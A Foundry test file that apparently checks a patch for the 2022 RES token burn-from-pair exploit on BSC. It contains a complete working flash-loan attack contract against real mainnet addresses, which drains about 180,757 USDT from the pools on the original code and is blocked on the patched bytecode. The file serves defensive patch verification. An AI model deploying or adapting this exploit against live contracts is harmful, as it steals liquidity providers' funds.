// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";
import "./../interface.sol";

// Patch verification for the RES token (BSC, Oct 2022) burn-from-pair exploit.
//
// The fix (patch/fix.diff): _thisAToB() still sells the token contract's tax RES through
// the router, but no longer does `_burn(_swapV2Pair, burnNumber)` + `sync()` afterwards,
// so the pair keeps the RES it paid USDT for. The patched runtime in
// patch/runtime/<address>.hex is the patched source (patch/src/BEP20TokenA.sol) compiled
// with the on-chain contract's exact compiler settings; it is built by crypto-training's
// scripts/build-poc-patch.mjs and is the same code the EVM Playground runs in "Patched" mode.
//
// Run: _shared/run_poc.sh 2022-10-RES_exp --match-path test/RES_patch.sol -vv

interface IRESToken is IERC20 {
    function thisAToB() external;
}

IUSDT constant USDT_TOKEN = IUSDT(0x55d398326f99059fF775485246999027B3197955);
IERC20 constant ALL_TOKEN = IERC20(0x04C0f31C0f59496cf195d2d7F1dA908152722DE7);
IPancakeRouter constant PS_ROUTER = IPancakeRouter(payable(0x10ED43C718714eb63d5aA57B78B54704E256024E));
IPancakePair constant USDT_WBNB_PAIR = IPancakePair(0x16b9a82891338f9bA80E2D6970FddA79D1eb0daE);
IPancakePair constant USDT_RES_PAIR = IPancakePair(0x05ba2c512788bd95cd6D61D3109c53a14b01c82A);
IPancakePair constant USDT_ALL_PAIR = IPancakePair(0x1B214e38C5e861c56e12a69b6BAA0B45eFe5C8Eb);
IRESToken constant RES_TOKEN = IRESToken(0xecCD8B08Ac3B587B7175D40Fb9C60a20990F8D21);
address constant BUYER = 0x3F693Effc53908d517F186A20431f756C90c2229;

/// The DeFiHackLabs attack from test/RES_exp.sol (testExploit + pancakeCall), moved into
/// its own contract so it can run against both versions. With `adaptive` set, the final
/// RES dump asks for the most USDT the pair will actually give (instead of the hardcoded
/// 1,905,851 USDT) and reverts with the shortfall if the loan cannot be repaid.
contract RESAttacker {
    error Shortfall(uint256 have, uint256 owe);

    bool public adaptive;

    constructor(bool adaptive_) {
        adaptive = adaptive_;
    }

    function attack() external {
        USDT_WBNB_PAIR.swap(10_014_120_886_666_860_414_836_616, 0, address(this), "borrowusdt");
    }

    function pancakeCall(address, uint256 amount0, uint256, bytes calldata) external {
        require(msg.sender == address(USDT_WBNB_PAIR), "only flash pair");
        USDT_TOKEN.approve(address(PS_ROUTER), type(uint256).max);

        USDT_TOKEN.transfer(address(USDT_RES_PAIR), 476_862_899_365_088_591_182_696);
        USDT_RES_PAIR.swap(0, 71_519_292_481_906, BUYER, "");
        USDT_TOKEN.transfer(address(USDT_RES_PAIR), 953_725_798_730_177_182_365_392);
        USDT_RES_PAIR.swap(0, 22_030_478_307_020, BUYER, "");
        USDT_TOKEN.transfer(address(USDT_RES_PAIR), 1_430_588_698_095_265_773_548_088);
        USDT_RES_PAIR.swap(0, 7_810_673_572_823, BUYER, "");
        USDT_TOKEN.transfer(address(USDT_RES_PAIR), 1_907_451_597_460_354_364_730_784);
        USDT_RES_PAIR.swap(0, 3_504_534_400_905, BUYER, "");
        USDT_TOKEN.transfer(address(USDT_RES_PAIR), 2_384_314_496_825_442_955_913_480);
        USDT_RES_PAIR.swap(0, 1_845_944_923_363, BUYER, "");
        USDT_TOKEN.transfer(address(USDT_RES_PAIR), 2_861_177_396_190_531_547_096_176);
        USDT_RES_PAIR.swap(0, 1_084_945_873_965, BUYER, "");

        RES_TOKEN.thisAToB();

        uint256 resBalance = RES_TOKEN.balanceOf(BUYER);
        uint256 allBalance = ALL_TOKEN.balanceOf(BUYER);

        ALL_TOKEN.transferFrom(BUYER, address(USDT_ALL_PAIR), allBalance);
        (uint256 reserve0, uint256 reserve1,) = USDT_ALL_PAIR.getReserves();
        uint256 getValue = (allBalance * reserve1) / (allBalance + reserve0);
        uint256 getUsdAmount = getValue - ((getValue * 10) / 10_000);
        USDT_ALL_PAIR.swap(0, getUsdAmount, address(this), "");

        RES_TOKEN.transferFrom(BUYER, address(USDT_RES_PAIR), resBalance);
        uint256 usdtOut = 1_905_851_854_454_828_201_052_166;
        if (adaptive) {
            // token0 = USDT, token1 = RES: price the RES that actually arrived in the pair.
            (uint256 rUsdt, uint256 rRes,) = USDT_RES_PAIR.getReserves();
            uint256 resIn = RES_TOKEN.balanceOf(address(USDT_RES_PAIR)) - rRes;
            usdtOut = PS_ROUTER.getAmountOut(resIn, rRes, rUsdt);
        }
        USDT_RES_PAIR.swap(usdtOut, 0, address(this), "");

        uint256 refund = amount0 + ((amount0 * 251) / 100_000);
        uint256 have = USDT_TOKEN.balanceOf(address(this));
        if (adaptive && have < refund) revert Shortfall(have, refund);
        USDT_TOKEN.transfer(address(USDT_WBNB_PAIR), refund);
    }
}

contract RESPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0xeccd8b08ac3b587b7175d40fb9c60a20990f8d21.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 21_948_016);
        vm.label(address(USDT_TOKEN), "USDT_TOKEN");
        vm.label(address(USDT_RES_PAIR), "USDT_RES_PAIR");
        vm.label(address(USDT_ALL_PAIR), "USDT_ALL_PAIR");
        vm.label(address(RES_TOKEN), "RES_TOKEN");
        // anvil_state.json stores these four EOAs (the raw-swap recipient and three
        // fee/LP payees) with code 0x00, so RES's `isContract` check rejects transfers
        // to them ("no white contract") and even the original testExploit fails offline.
        // On BSC they are plain EOAs; give them back empty code.
        vm.etch(BUYER, "");
        vm.etch(0xe3f0C9F99BECced5197300d64ea3a814ECD862f7, ""); // RES _lpAddress
        vm.etch(0xea0A6E3c511bbD10f4519EcE37Dc24887e11b55d, "");
        vm.etch(0x272dC5Ab4Aba4c80DcD5dc46299dB44614d32Edd, "");
    }

    function _applyPatch() internal {
        vm.etch(address(RES_TOKEN), vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _deployAttacker(bool adaptive) internal returns (RESAttacker attacker) {
        attacker = new RESAttacker{salt: bytes32(uint256(adaptive ? 2 : 1))}(adaptive);
        // The original test's two vm.prank(BUYER) approvals.
        vm.prank(BUYER);
        RES_TOKEN.approve(address(attacker), type(uint256).max);
        vm.prank(BUYER);
        ALL_TOKEN.approve(address(attacker), type(uint256).max);
    }

    function _poolUsdt() internal view returns (uint256 resPool, uint256 allPool) {
        resPool = USDT_TOKEN.balanceOf(address(USDT_RES_PAIR));
        allPool = USDT_TOKEN.balanceOf(address(USDT_ALL_PAIR));
    }

    /// Control: on the original code the attack drains the pools for ~180,757 USDT.
    function test_vulnerable_exploitDrainsPools() public {
        (uint256 resBefore, uint256 allBefore) = _poolUsdt();
        RESAttacker attacker = _deployAttacker(false);
        attacker.attack();
        (uint256 resAfter, uint256 allAfter) = _poolUsdt();
        uint256 profit = USDT_TOKEN.balanceOf(address(attacker));
        emit log_named_decimal_uint("vulnerable: attacker USDT profit", profit, 18);
        emit log_named_decimal_uint("vulnerable: RES/USDT pool USDT before", resBefore, 18);
        emit log_named_decimal_uint("vulnerable: RES/USDT pool USDT after", resAfter, 18);
        emit log_named_decimal_uint("vulnerable: ALL/USDT pool USDT before", allBefore, 18);
        emit log_named_decimal_uint("vulnerable: ALL/USDT pool USDT after", allAfter, 18);
        assertEq(profit, 180_757_719_881_106_660_102_346, "attacker nets ~180,757.72 USDT");
        assertLt(resAfter, resBefore, "RES/USDT pool lost USDT");
    }

    /// The same attack against the patched token: the RES dump cannot take out 1.9M USDT
    /// any more (Pancake: K), the whole flash-loan transaction unwinds, nothing is lost.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        (uint256 resBefore, uint256 allBefore) = _poolUsdt();
        RESAttacker attacker = _deployAttacker(false);
        vm.expectRevert(bytes("Pancake: K"));
        attacker.attack();
        (uint256 resAfter, uint256 allAfter) = _poolUsdt();
        emit log_named_decimal_uint("patched: attacker USDT", USDT_TOKEN.balanceOf(address(attacker)), 18);
        emit log_named_decimal_uint("patched: RES/USDT pool USDT after", resAfter, 18);
        emit log_named_decimal_uint("patched: ALL/USDT pool USDT after", allAfter, 18);
        assertEq(USDT_TOKEN.balanceOf(address(attacker)), 0, "attacker gains nothing");
        assertEq(resAfter, resBefore, "RES/USDT pool keeps its USDT");
        assertEq(allAfter, allBefore, "ALL/USDT pool keeps its USDT");
    }

    /// Not just the hardcoded amount: dumping the RES for the most USDT the patched pair
    /// will give still leaves the attacker short of the flash-loan repayment.
    function test_patched_bestCaseDumpCannotRepayLoan() public {
        _applyPatch();
        RESAttacker attacker = _deployAttacker(true);
        try attacker.attack() {
            revert("adaptive attack should not be able to repay the flash loan");
        } catch (bytes memory err) {
            assertEq(bytes4(err), RESAttacker.Shortfall.selector, "reverts on the repayment shortfall");
            (uint256 have, uint256 owe) = abi.decode(_tail(err), (uint256, uint256));
            emit log_named_decimal_uint("patched (best-case dump): USDT before repay", have, 18);
            emit log_named_decimal_uint("patched (best-case dump): flash loan owed", owe, 18);
            emit log_named_decimal_uint("patched (best-case dump): shortfall", owe - have, 18);
            assertLt(have, owe);
        }
    }

    /// The sweep still works for honest use: an ordinary buy leaves tax RES in the token
    /// contract, thisAToB() converts all of it to ALL, and the RES/USDT pair's product
    /// of reserves does not shrink (on the original code it drops).
    function test_patched_sweepConvertsTaxWithoutShrinkingPool() public {
        _applyPatch();
        address alice = makeAddr("alice");
        deal(address(USDT_TOKEN), alice, 10_000 ether);

        address[] memory path = new address[](2);
        path[0] = address(USDT_TOKEN);
        path[1] = address(RES_TOKEN);
        vm.startPrank(alice, alice);
        USDT_TOKEN.approve(address(PS_ROUTER), type(uint256).max);
        PS_ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(
            10_000 ether, 0, path, alice, block.timestamp
        );
        vm.stopPrank();
        assertGt(RES_TOKEN.balanceOf(alice), 0, "alice bought RES");

        uint256 tax = RES_TOKEN.balanceOf(address(RES_TOKEN));
        assertGt(tax, 0, "buy tax accrued in the token contract");
        uint256 allBefore = ALL_TOKEN.balanceOf(address(RES_TOKEN));
        (uint256 u0, uint256 r0,) = USDT_RES_PAIR.getReserves();

        RES_TOKEN.thisAToB();

        (uint256 u1, uint256 r1,) = USDT_RES_PAIR.getReserves();
        emit log_named_decimal_uint("patched: tax RES swept", tax, 8);
        emit log_named_decimal_uint("patched: pool RES reserve before sweep", r0, 8);
        emit log_named_decimal_uint("patched: pool RES reserve after sweep", r1, 8);
        assertEq(RES_TOKEN.balanceOf(address(RES_TOKEN)), 0, "all tax RES swept");
        assertGt(ALL_TOKEN.balanceOf(address(RES_TOKEN)), allBefore, "converted to ALL");
        assertEq(r1, r0 + tax, "the sold RES stays in the pair");
        assertGe(u1 * r1, u0 * r0, "x*y does not shrink");
        assertEq(RES_TOKEN.balanceOf(address(USDT_RES_PAIR)), r1, "pair balance matches reserve");
    }

    /// Plain transfers (which also run the sweep) still move the exact amount.
    function test_patched_plainTransferStillWorks() public {
        _applyPatch();
        address alice = makeAddr("alice");
        address bob = makeAddr("bob");
        deal(address(RES_TOKEN), alice, 1_000e8);
        uint256 a = RES_TOKEN.balanceOf(alice);
        vm.prank(alice, alice);
        RES_TOKEN.transfer(bob, a / 2);
        assertEq(RES_TOKEN.balanceOf(bob), a / 2, "bob received");
        assertEq(RES_TOKEN.balanceOf(alice), a - a / 2, "alice debited");
    }

    function _tail(bytes memory err) private pure returns (bytes memory out) {
        out = new bytes(err.length - 4);
        for (uint256 i = 0; i < out.length; i++) out[i] = err[i + 4];
    }
}
